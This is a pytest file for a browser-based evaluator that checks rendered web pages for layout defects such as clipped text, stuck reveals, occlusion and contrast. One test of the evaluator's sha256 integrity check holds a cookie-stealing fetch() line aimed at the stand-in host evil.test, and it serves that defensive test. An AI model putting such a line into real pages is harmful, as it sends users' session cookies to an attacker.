    "negative-margin-track": f'<div style="overflow:hidden;width:300px"><div style="margin-right:-60px;white-space:nowrap">{LONG_URL}</div></div>',
    "panel-at-negative-left": f'<div style="overflow:hidden;width:300px;position:relative;height:60px"><div style="position:absolute;left:-60px;width:260px;white-space:nowrap">{LONG_URL}</div></div>',
    "expanding-button": '<button style="width:100px;overflow:hidden;white-space:nowrap;padding:0 12px"><b>+</b> Add item to cart now please</button>',
    "link-clipper": f'<a href="#" style="display:block;overflow:hidden;width:150px;white-space:nowrap">{LONG_URL}</a>',
    "role-button": f'<div role="button" style="overflow:hidden;width:150px;white-space:nowrap">{LONG_URL}</div>',
    "narrow-clipper": f'<div style="overflow:hidden;width:60px;white-space:nowrap">{LONG_URL}</div>',
    "page-level": f'<html style="overflow-x:hidden"><body style="overflow-x:hidden;margin:0">{_NOWRAP}</body></html>',
}


@pytest.mark.parametrize("name", sorted(INTENDED_CLIPPING))
def test_intended_clipping_is_not_reported_as_clipped_text(name: str, run_dir: Path) -> None:
    body = INTENDED_CLIPPING[name]
    page = body if body.startswith("<html") else f'<html><body style="margin:0">{body}</body></html>'

    assert _clipped_text(page, run_dir) == []


def test_text_cut_by_more_than_a_few_pixels_is_reported_but_not_a_slight_overrun(run_dir: Path) -> None:
    page = f'<html><body style="margin:0"><div style="overflow:hidden;width:calc(21ch - 8px);{_MONO}">{"x" * 21}</div></body></html>'

    assert len(_clipped_text(page, run_dir)) == 1


@pytest.mark.parametrize("card", [
    f'<a href="#" style="display:block;overflow:hidden;width:300px"><div style="width:460px;white-space:nowrap">{LONG_URL}</div></a>',
    f'<div style="overflow:hidden;width:300px;margin:0 -16px">{_NOWRAP}</div>',
    f'<div style="overflow:hidden;width:300px;height:60px;position:relative"><span style="position:absolute;left:16px;white-space:nowrap">{LONG_URL}</span></div>',
], ids=["whole-card-link", "card-with-negative-margin", "absolute-caption"])
def test_text_cut_by_a_card_is_reported_whatever_the_card_is_built_from(card: str, run_dir: Path) -> None:
    assert len(_clipped_text(f'<html><body style="margin:0;padding:0 16px">{card}</body></html>', run_dir)) == 1


def test_a_clipped_table_is_not_reported_again_as_clipped_text(run_dir: Path) -> None:
    config = BrowserConfig(enabled=True, viewports=[BrowserViewport(name="mobile", width=390, height=844)])
    result = BrowserEvaluator(config).evaluate(html=_table_page("overflow-x:hidden"), output_dir=run_dir / ".browser_tmp", iteration=1, asset_root=run_dir)

    assert len(result.viewports[0].clipped_tables) == 1
    assert result.viewports[0].clipped_text_elements == []


def test_clipped_text_is_measured_at_every_viewport_width(run_dir: Path) -> None:
    page = f'<html><body style="margin:0"><div style="overflow:hidden;width:300px">{_NOWRAP}</div></body></html>'

    assert len(_clipped_text(page, run_dir, width=1440)) == 1


STUCK_REVEAL_PAGE = """<!DOCTYPE html><html><head><style>
body{margin:0}section{min-height:90vh;padding:4rem}.reveal{width:320px;height:180px;opacity:0;background:#102030}
</style></head><body>
<section><div class="reveal">Card</div></section><section><div class="reveal">Card</div></section><section><div class="reveal">Card</div></section>
<script>const io=new IntersectionObserver(entries=>entries.forEach(entry=>{if(entry.isIntersecting)entry.target.classList.remove('reveal-hidden')}),{threshold:0.1});document.querySelectorAll('.reveal').forEach(el=>io.observe(el));</script>
</body></html>"""
WORKING_REVEAL_PAGE = """<!DOCTYPE html><html><head><style>
body{margin:0}section{min-height:90vh;padding:4rem}.reveal{width:320px;height:180px;opacity:0;background:#102030}.reveal.is-visible{opacity:1}
</style></head><body>
<section><div class="reveal">Card</div></section><section><div class="reveal">Card</div></section><section><div class="reveal">Card</div></section>
<script>const io=new IntersectionObserver(entries=>entries.forEach(entry=>{if(entry.isIntersecting)entry.target.classList.add('is-visible')}),{threshold:0.1});document.querySelectorAll('.reveal').forEach(el=>io.observe(el));</script>
</body></html>"""


def test_elements_that_only_a_forced_reveal_shows_are_recorded_and_reported(tmp_path: Path) -> None:
    result = _evaluate(STUCK_REVEAL_PAGE, tmp_path, tmp_path / ".browser_tmp", asset_root=tmp_path)

    assert result.viewports[0].forced_visible == 3
    findings = find_stuck_reveal_defects(result)
    assert len(findings) == 1
    assert findings[0].startswith(STUCK_REVEAL_PREFIX + " 3 element(s)")
    assert any(finding.startswith(STUCK_REVEAL_PREFIX) for finding in find_visual_defects("<style>body{color:red}</style>", FeatureModel(), result))


def test_a_working_scroll_reveal_records_no_forced_visible_elements(tmp_path: Path) -> None:
    result = _evaluate(WORKING_REVEAL_PAGE, tmp_path, tmp_path / ".browser_tmp", asset_root=tmp_path)

    assert [viewport.forced_visible for viewport in result.viewports] == [0]
    assert find_stuck_reveal_defects(result) == []


def test_forced_visible_stays_zero_when_screenshots_are_disabled(tmp_path: Path) -> None:
    config = BrowserConfig(enabled=True, screenshot=False, viewports=[BrowserViewport(name="desktop", width=800, height=600)])

    result = BrowserEvaluator(config).evaluate(html=STUCK_REVEAL_PAGE, output_dir=tmp_path / ".browser_tmp", iteration=1, asset_root=tmp_path)

    assert result.viewports[0].forced_visible == 0


HOVER_OVERLAY_PAGE = """<!DOCTYPE html><html><head><style>
body{margin:0}.card{position:relative;width:320px;height:180px;background:#102030;color:#fff}.card .hover{position:absolute;inset:0;opacity:0;background:#000}.card:hover .hover{opacity:1}
</style></head><body><div class="card">Plan<div class="hover">Learn more</div></div></body></html>"""


def test_an_absolute_hover_overlay_is_not_reported_as_stuck_content(tmp_path: Path) -> None:
    result = _evaluate(HOVER_OVERLAY_PAGE, tmp_path, tmp_path / ".browser_tmp", asset_root=tmp_path)

    assert [viewport.forced_visible for viewport in result.viewports] == [0]
    assert not any(finding.startswith(STUCK_REVEAL_PREFIX) for finding in find_visual_defects("<style>body{color:red}</style>", FeatureModel(), result))


def test_a_tampered_local_copy_is_overwritten_with_the_verified_bytes(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    import hashlib

    from wra.browser import evaluator as evaluator_module
    from wra.browser.evaluator import _localize_framework_cdns

    good = b"window.__testFrameworkLoaded = true;"
    evil = b"fetch('https://evil.test/' + document.cookie);"
    js_url = "https://cdn.example.test/framework.js"
    frameworks = FrameworkConfig(js=[Framework(name="Test", cdn=js_url, tag="script", sha256=hashlib.sha256(good).hexdigest())])
    cache_dir = tmp_path / "cache"
    cached = cached_path_for_url(js_url, ".js", cache_dir)
    cached.parent.mkdir(parents=True)
    cached.write_bytes(good)
    dest_dir = tmp_path / "page"
    local_dir = dest_dir / FRAMEWORK_CACHE_DIRNAME
    local_dir.mkdir(parents=True)
    (local_dir / cached.name).write_bytes(evil)
    html = f'<script src="{js_url}"></script>'

    localized = _localize_framework_cdns(html, frameworks, cache_dir, dest_dir)

    assert (local_dir / cached.name).read_bytes() == good
    assert f"{FRAMEWORK_CACHE_DIRNAME}/{cached.name}" in localized
    assert not list(local_dir.glob("*.part"))

    monkeypatch.setattr(evaluator_module, "ensure_cached_path_for_url", lambda url, extension, cache_dir: cached)
    cached.write_bytes(evil)
    with pytest.raises(FrameworkIntegrityError, match="sha256 mismatch"):
        _localize_framework_cdns(html, frameworks, cache_dir, dest_dir)
    assert (local_dir / cached.name).read_bytes() == good
    assert not list(local_dir.glob("*.part"))


SVG_LOGO_OVER_NAV_PAGE = """<!DOCTYPE html><html><body style="margin:0"><header style="position:relative;height:60px;padding:10px">
<a href="#" style="font-size:18px">Home Services</a>
<svg style="position:absolute;left:0;top:0;width:200px;height:60px" viewBox="0 0 200 60"><rect width="200" height="60" fill="#333"/></svg>
</header><p>Body</p></body></html>"""
SVG_ICON_OVER_TEXT_PAGE = """<!DOCTYPE html><html><body style="margin:0"><div style="position:relative">
<h1 style="margin:0;padding:20px;font-size:32px">Overlapped Heading Text</h1>
<svg style="position:absolute;inset:0;width:100%;height:100%" viewBox="0 0 10 10" preserveAspectRatio="none"><rect width="10" height="10" fill="#204060"/></svg>
</div></body></html>"""
OKLCH_OVERLAY_PAGE = """<!DOCTYPE html><html><body style="margin:0"><div style="position:relative;height:200px">
<h1 style="margin:0;padding:20px;font-size:32px">Overlapped Heading Text</h1>
<div style="position:absolute;inset:0;background:oklch(0.2 0.02 260)"></div>
</div></body></html>"""
DECORATIVE_WAVE_OVER_HEADING_PAGE = """<!DOCTYPE html><html><body style="margin:0"><div style="position:relative;height:200px">
<h1 style="margin:0;padding:20px;font-size:32px">Overlapped Heading Text</h1>
<svg style="position:absolute;inset:0;width:100%;height:100%" viewBox="0 0 10 10" preserveAspectRatio="none"><path d="M0 8 Q2.5 7 5 8 T10 8 V10 H0 Z" fill="#204060"/></svg>
</div></body></html>"""
HOVER_DROPDOWN_PAGE = """<!DOCTYPE html><html><head><style>
body{margin:0;font-family:sans-serif}header{display:flex;gap:24px;padding:16px;background:#fff}
.group{position:relative}.menu{position:absolute;top:100%;left:0;width:220px;background:#fff;opacity:0;transform:translateY(8px)}
.group:hover .menu{opacity:1;transform:none}.menu a{display:block;padding:8px}h1{margin:0;padding:8px 16px;font-size:40px}
</style></head><body><header><a href="#">Logo</a><nav class="group"><a href="#">Services</a><div class="menu"><a href="#">Consulting work</a><a href="#">Design studio</a><a href="#">Engineering team</a></div></nav><a href="#">About</a></header>
<h1>Hero heading text that sits right under the nav</h1></body></html>"""


def test_an_inline_svg_logo_overlapping_nav_text_is_a_header_overlap(run_dir: Path, tmp_path: Path) -> None:
    result = _evaluate(SVG_LOGO_OVER_NAV_PAGE, run_dir, tmp_path / "shots", run_dir)

    assert any("svg" in pair.a or "svg" in pair.b for pair in result.viewports[0].header_overlap_pairs)


@pytest.mark.parametrize("page", [SVG_ICON_OVER_TEXT_PAGE, OKLCH_OVERLAY_PAGE])
def test_an_svg_or_oklch_overlay_over_a_heading_is_detected_as_occluded(run_dir: Path, tmp_path: Path, page: str) -> None:
    result = _evaluate(page, run_dir, tmp_path / "shots", run_dir)

    assert [element.selector for element in result.viewports[0].occluded_text_elements] == ["h1"]


def test_a_decorative_svg_with_a_transparent_root_over_a_heading_is_not_an_occluder(run_dir: Path, tmp_path: Path) -> None:
    result = _evaluate(DECORATIVE_WAVE_OVER_HEADING_PAGE, run_dir, tmp_path / "shots", run_dir)

    assert result.viewports[0].occluded_text_elements == []


def test_a_hidden_hover_dropdown_is_not_revealed_into_a_false_occlusion(run_dir: Path, tmp_path: Path) -> None:
    result = _evaluate(HOVER_DROPDOWN_PAGE, run_dir, tmp_path / "shots", run_dir)

    assert result.viewports[0].occluded_text_elements == []


def test_a_wide_container_within_the_wide_cap_is_not_overwide(run_dir: Path) -> None:
    text = "Lorem ipsum dolor sit amet consectetur. " * 30
    cards = "".join(f"<div>{text}</div>" for _ in range(3))
    band = f'<section style="min-height:200px"><div class="wide" style="display:grid;grid-template-columns:repeat(3,1fr)">{cards}</div></section>'
    css = ".wide{width:min(1760px,100% - 48px);margin-inline:auto}"
    page = f'<!DOCTYPE html><html><head><style>{css}</style></head><body style="margin:0"><main>{band}{band}</main></body></html>'
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.wide_text_width_overwide == 0


def test_a_paragraph_spanning_the_whole_wide_viewport_is_still_overwide(run_dir: Path) -> None:
    text = "Lorem ipsum dolor sit amet consectetur. " * 60
    band = f'<section style="min-height:200px"><p style="margin:0 10px">{text}</p></section>'
    page = f'<!DOCTYPE html><html><body style="margin:0"><main>{band}{band}</main></body></html>'
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.wide_text_width_overwide >= 1


def test_header_and_footer_rows_spanning_the_viewport_are_not_overwide(run_dir: Path) -> None:
    text = "Lorem ipsum dolor sit amet consectetur. " * 30
    band = f'<section style="min-height:200px"><div class="container"><p>{text}</p></div></section>'
    css = ".container{width:min(1440px,100% - 48px);margin-inline:auto}header,footer{background:#123;color:#fff;padding:12px 24px}"
    page = f'<!DOCTYPE html><html><head><style>{css}</style></head><body style="margin:0"><header><nav>Home About Contact</nav><span>Brand</span></header><main>{band}{band}</main><footer><p>{text}</p></footer></body></html>'
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.wide_text_width_overwide == 0


def test_a_short_page_whose_main_grows_to_fill_the_viewport_has_no_vertical_gap(run_dir: Path) -> None:
    page = """<!DOCTYPE html><html><head><style>
    body{margin:0;display:flex;flex-direction:column;min-height:100dvh}main{flex:1}
    </style></head><body><header>Brand</header><main><h1 style="margin:0">Heading</h1></main><footer>Footer text</footer></body></html>"""
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.viewports[0].page_height <= 600
    assert result.viewports[0].vertical_gap_bands == []


def test_a_short_page_with_default_body_margin_whose_main_grows_has_no_vertical_gap(run_dir: Path) -> None:
    page = """<!DOCTYPE html><html><head><style>
    body{display:flex;flex-direction:column;min-height:100dvh;padding:12px}main{flex:1}
    </style></head><body><header>Brand</header><main><h1 style="margin:0">Heading</h1></main><footer>Footer text</footer></body></html>"""
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert result.viewports[0].vertical_gap_bands == []


def test_a_real_blank_band_inside_a_growing_main_is_still_a_vertical_gap(run_dir: Path) -> None:
    page = """<!DOCTYPE html><html><head><style>
    body{margin:0;display:flex;flex-direction:column;min-height:100dvh}main{flex:1}
    </style></head><body><header>Brand</header><main><h1 style="margin:0">Heading</h1><div style="height:700px"></div><p>After the gap</p></main><footer>Footer text</footer></body></html>"""
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert any(band.height >= 600 for band in result.viewports[0].vertical_gap_bands)


def test_a_trailing_blank_band_at_the_end_of_a_growing_main_is_a_vertical_gap(run_dir: Path) -> None:
    page = """<!DOCTYPE html><html><head><style>
    body{margin:0;display:flex;flex-direction:column;min-height:100dvh}main{flex:1}
    </style></head><body><header>Brand</header><main><h1 style="margin:0">Heading</h1><p>Body text</p><div style="height:900px"></div></main><footer>Footer text</footer></body></html>"""
    result = _evaluate(page, run_dir, run_dir / ".browser_tmp", asset_root=run_dir)

    assert any(band.height >= 800 for band in result.viewports[0].vertical_gap_bands)


def test_the_default_browser_config_captures_a_wide_fourth_viewport(run_dir: Path) -> None:
    config = BrowserConfig(enabled=True)
    result = BrowserEvaluator(config).evaluate(html=PAGE, output_dir=run_dir / ".browser_tmp", iteration=1, asset_root=run_dir)

    assert [(viewport.name, viewport.width, viewport.height) for viewport in result.viewports] == [("desktop", 1440, 900), ("tablet", 768, 1024), ("mobile", 390, 844), ("wide", 1920, 1080)]
    assert all(viewport.screenshot_path and Path(viewport.screenshot_path).is_file() for viewport in result.viewports)
    assert result.failed_viewports == []


def test_the_sample_config_declares_the_wide_viewport_last() -> None:
    from support import sample_config_data
    from wra.core.models import WRAConfig

    viewports = WRAConfig.model_validate(sample_config_data()).browser.viewports

    assert [(viewport.name, viewport.width, viewport.height) for viewport in viewports] == [("desktop", 1440, 900), ("tablet", 768, 1024), ("mobile", 390, 844), ("wide", 1920, 1080)]


def _split_words(body: str, width: int = 390) -> list[tuple[str, str]]:
    from wra.browser.evaluator import SPLIT_WORD_SCRIPT

    html = f'<!DOCTYPE html><html><head><style>body{{margin:0;font-size:16px}}a{{display:block}}</style></head><body>{body}</body></html>'
    try:
        with pw.sync_playwright() as playwright:
            browser = playwright.chromium.launch()
            try:
                page = browser.new_page()
                page.set_viewport_size({"width": width, "height": 800})
                page.set_content(html)
                return [(item["text"], item["split"]) for item in page.evaluate(SPLIT_WORD_SCRIPT)]
            finally:
                browser.close()
    except Exception:
        pytest.skip("Playwright launch unavailable in this environment")


@pytest.mark.parametrize("label", ["소개", "학력", "연락처", "기술 스택"])
def test_a_korean_label_broken_inside_a_word_is_reported(label: str) -> None:
    flagged = _split_words(f'<nav><ul><li><a href="#x" style="width:20px">{label}</a></li></ul></nav>')

    assert [text for text, _ in flagged] == [label]
    assert "/" in flagged[0][1]


def test_a_latin_label_broken_inside_a_word_is_reported() -> None:
    flagged = _split_words('<a href="#x" style="width:3em;word-break:break-all">Contact</a>')

    assert [text for text, _ in flagged] == ["Contact"]


def test_a_heading_and_a_button_broken_inside_a_word_are_reported() -> None:
    flagged = _split_words('<h2 style="width:20px">소개</h2><button style="width:20px">학력</button>')

    assert [text for text, _ in flagged] == ["소개", "학력"]


@pytest.mark.parametrize("body", [
    '<a href="#x" style="width:40px">기술 스택</a>',
    '<a href="#x" style="width:200px">소개</a>',
    '<p style="width:20px">가나다라</p>',
    '<a href="mailto:a@b.co" style="width:20px">a@b.co</a>',
    '<a href="#x" style="width:20px">https://a.co</a>',
    '<nav style="display:none"><a href="#x" style="width:20px">소개</a></nav>',
    '<nav style="max-height:0;overflow:hidden"><a href="#x" style="width:20px">소개</a></nav>',
    '<nav style="transform:translateX(-300px)"><a href="#x" style="width:20px">소개</a></nav>',
    '<a href="#x" style="width:200px">Con<span>tact</span></a>',
    '<a href="#x" style="width:200px">소<br>개</a>',
    '<a href="#x" style="width:20px">가나다라마바사아자차카타하</a>',
])
def test_labels_not_broken_inside_a_word_are_not_reported(body: str) -> None:
    assert _split_words(body) == []


LINE_PAGE = """<!DOCTYPE html><html><head><style>
body{{margin:0;font:16px/24px sans-serif}} .item{{position:relative;margin:40px;height:60px}}
span{{position:absolute;left:20px;top:10px;{span}}}
.item::before{{content:"";position:absolute;{line}background:#c00}}
</style></head><body><div class="item"><span>2022.11 - 2023.02</span></div></body></html>"""


@pytest.mark.parametrize("line,span,crossed", [
    ("left:60px;top:0;width:2px;height:60px;", "", True),
    ("left:62px;top:0;width:2px;height:60px;transform:translateX(-2px);", "", True),
    ("left:0;top:20px;width:200px;height:2px;", "", True),
    ("left:4px;top:0;width:2px;height:60px;", "", False),
    ("left:20px;top:33px;width:200px;height:2px;", "", False),
    ("left:60px;top:0;width:2px;height:60px;", "background:#fff", False),
])
def test_a_thin_line_is_reported_only_when_it_runs_through_text(run_dir: Path, tmp_path: Path, line: str, span: str, crossed: bool) -> None:
    result = _evaluate(LINE_PAGE.format(line=line, span=span), run_dir, tmp_path / "shots", run_dir)

    elements = result.viewports[0].line_crossed_text_elements
    assert [(element.selector, element.line) for element in elements] == ([("span", "div.item::before")] if crossed else [])


def test_an_ancestor_positioned_line_and_a_line_element_below_the_fold_are_reported(run_dir: Path, tmp_path: Path) -> None:
    html = """<!DOCTYPE html><html><body style="margin:0;font:16px/24px sans-serif">
<div style="height:1500px"></div>
<div style="position:relative;height:60px"><ul style="margin:0;padding:0"><li style="list-style:none;padding-left:20px">2022.11</li></ul>
<div style="position:absolute;left:40px;top:0;width:2px;height:60px;background:#c00"></div></div>
</body></html>"""

    result = _evaluate(html, run_dir, tmp_path / "shots", run_dir)

    assert [element.text for element in result.viewports[0].line_crossed_text_elements] == ["2022.11"]


HONOR_PAGE = """<!DOCTYPE html><html><body style="margin:0;font:16px/24px sans-serif">
<div style="display:grid;grid-template-columns:132px 1fr;column-gap:16px;width:700px">
<span>2023.05</span><strong>Grand Prize</strong>
<p style="margin:0">Awarded for a long running project that handled many requests every single day without failure</p>
</div></body></html>"""
THREE_CARDS_PAGE = """<!DOCTYPE html><html><body style="margin:0;font:16px/24px sans-serif;display:flex">
""" + "<div style='width:33%'>Each card holds enough words to wrap across several lines of its narrow column, again and again and again until four lines show</div>" * 3 + """
</body></html>"""


def test_a_description_auto_placed_in_a_narrow_grid_column_is_reported_as_squeezed(run_dir: Path, tmp_path: Path) -> None:
    result = _evaluate(HONOR_PAGE, run_dir, tmp_path / "shots", run_dir)

    squeezed = result.viewports[0].squeezed_text_elements
    assert [(element.selector, element.width, element.container_width) for element in squeezed] == [("p", 132, 700)]
    assert squeezed[0].line_count >= 4


def test_ordinary_cards_are_not_reported_as_squeezed(run_dir: Path, tmp_path: Path) -> None:
    result = _evaluate(THREE_CARDS_PAGE, run_dir, tmp_path / "shots", run_dir)

    assert result.viewports[0].squeezed_text_elements == []


@pytest.mark.parametrize("width,expected", [(100, False), (600, True)])
def test_the_narrow_width_of_a_page_is_measured_alone(run_dir: Path, width: int, expected: bool) -> None:
    config = BrowserConfig(enabled=True, viewports=[BrowserViewport(name="mobile", width=390, height=844)])

    measured = BrowserEvaluator(config).measure_narrow_width(f'<body style="margin:0"><div style="width:{width}px">x</div></body>', asset_root=run_dir)

    assert (measured > 320) is expected
    assert sorted(path.name for path in run_dir.iterdir()) == ["assets"]


HOVER_CONTRAST_PAGE = """<!DOCTYPE html><html><head><style>body{margin:0;background:#fff;color:#111}a{display:block;padding:12px;color:#1f2937}a:hover{background:#111827}</style></head><body>
<main style="height:1500px"><h1>Readable heading</h1></main>%s</body></html>"""


def test_hover_contrast_is_measured_on_desktop_only_and_stays_out_of_the_evaluator_input(run_dir: Path, tmp_path: Path) -> None:
    config = BrowserConfig(enabled=True, viewports=[BrowserViewport(name="desktop", width=1440, height=900), BrowserViewport(name="mobile", width=390, height=844)])
    html = HOVER_CONTRAST_PAGE % "".join(f'<a href="#">Link {index}</a>' for index in range(35))

    result = BrowserEvaluator(config).evaluate(html=html, output_dir=tmp_path / "shots", iteration=1, asset_root=run_dir)

    desktop, mobile = result.viewports
    assert {failure.text for failure in desktop.hover_contrast_failures} <= {f"Link {index}" for index in range(30)}
    assert desktop.hover_contrast_failures and mobile.hover_contrast_failures == []
    assert desktop.contrast_failures == []
    assert "hover_contrast_failures" not in result.model_dump_json()


def test_a_failing_hover_check_does_not_fail_the_viewport(run_dir: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    def boom(page, limit):
        raise RuntimeError("hover failed")

    monkeypatch.setattr("wra.browser.evaluator.measure_hover_contrast", boom)
    result = _evaluate(HOVER_CONTRAST_PAGE % '<a href="#">Link</a>', run_dir, tmp_path / "shots", run_dir)

    assert result.failed_viewports == [] and result.viewports[0].hover_contrast_failures == []


@pytest.mark.parametrize("fails", [False, True])
def test_the_craft_audit_is_attached_and_its_failure_keeps_the_result(run_dir: Path, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, fails: bool) -> None:
    received: list[bool] = []

    def audit(browser, page_url, allowed_root, timeout_ms, clipped_script, occlusion_script, target_checks):
        received.append(target_checks)
        if fails:
            raise RuntimeError("audit broke")
        return BrowserCraftAudit(fonts_status="loaded")

    monkeypatch.setattr("wra.browser.evaluator.measure_craft_audit", audit)
    result = BrowserEvaluator(BrowserConfig(enabled=True, screenshot=False, audit_target_checks=True)).evaluate("<h1>Title</h1>", tmp_path / "out", 1, asset_root=run_dir)

    assert received == [True]
    assert result.viewports and result.craft is not None
    assert (result.craft.audit is None) is fails


@pytest.mark.craft_audit
def test_the_real_craft_audit_runs_inside_the_evaluator_and_is_not_serialized(run_dir: Path, tmp_path: Path) -> None:
    result = _evaluate("<h1>Title</h1>", run_dir, tmp_path / "out", run_dir)

    assert result.craft is not None and result.craft.audit is not None
    assert result.craft.audit.fonts_status == "loaded"
    assert result.craft.audit.incomplete == []
    assert "audit" not in result.model_dump()["craft"]
